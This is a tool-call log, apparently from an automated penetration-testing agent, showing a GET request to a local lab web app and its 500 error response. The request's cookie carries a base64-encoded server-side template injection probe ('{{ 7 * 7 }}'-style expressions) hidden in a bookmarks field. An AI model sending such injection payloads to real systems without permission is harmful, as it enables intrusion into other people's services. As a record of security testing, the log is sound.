# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: ssti_check_in_name_field
- **Call ID**: 3JJFbj4nnhOBq2DNaVR76ZpSqpq

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Cookie: bookmarks=LSB7eyA3ICogNyB9fSwgeyduYW1lJzonVFRJVFNUSSBUZXN0JywndXJsJzonVFRJVEhUVFA6Ly94fXt7Nip9fScK; user=96ad785063674bd9a4ad7ec5febdc48e
    User-Agent: Mozilla/5.0
https: auto
method: GET
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32862/list
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32862/list)
[info] request packet (217 bytes):
GET /list HTTP/1.1
Host: 127.0.0.1:32862
User-Agent: Mozilla/5.0
Cookie: bookmarks=LSB7eyA3ICogNyB9fSwgeyduYW1lJzonVFRJVFNUSSBUZXN0JywndXJsJzonVFRJVEhUVFA6Ly94fXt7Nip9fScK; user=96ad785063674bd9a4ad7ec5febdc48e


[info] remote 127.0.0.1:32862 is open
[info] dns: 324ns, connect: 323.376µs, server: 9.910872ms, total: 10.911963ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:217] saved to /home/djx/yakit-projects/temp/http-request-3460354553.txt
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-1000617142.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 07:35:37 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
